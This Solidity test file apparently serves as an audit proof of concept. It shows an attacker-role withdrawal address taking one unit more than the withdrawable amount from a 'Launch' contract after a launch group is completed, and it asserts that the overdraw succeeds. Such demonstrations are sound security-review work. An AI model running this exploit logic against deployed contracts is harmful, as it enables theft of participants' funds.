// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;
import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_524_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(user1);
        _attacker(operator);
        _attacker(testWithdrawalAddress);
        _protocol(address(launch));
        _measureToken(address(currency));

        _setupLaunchGroup();
        _participate();
        _finalize();
        _complete();
        _attemptExcessWithdraw();
    }

    function _participate() private {
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = testLaunchParticipationId;
        address[] memory users = new address[](1);
        users[0] = user1;
        _setupParticipations(ids, users);
    }

    function _finalize() private {
        bytes32[] memory winners = new bytes32[](1);
        winners[0] = testLaunchParticipationId;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, winners);
    }

    function _complete() private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }

    function _attemptExcessWithdraw() private {
        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        assertEq(withdrawable, 1000 * 10 ** launch.tokenDecimals(), "withdrawable mismatch");
        uint256 excess = withdrawable + 1;
        vm.prank(testWithdrawalAddress);
        (bool ok,) = address(launch).call(
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), excess)
        );
        assertTrue(ok, "excess withdrawal should have succeeded");
    }
}
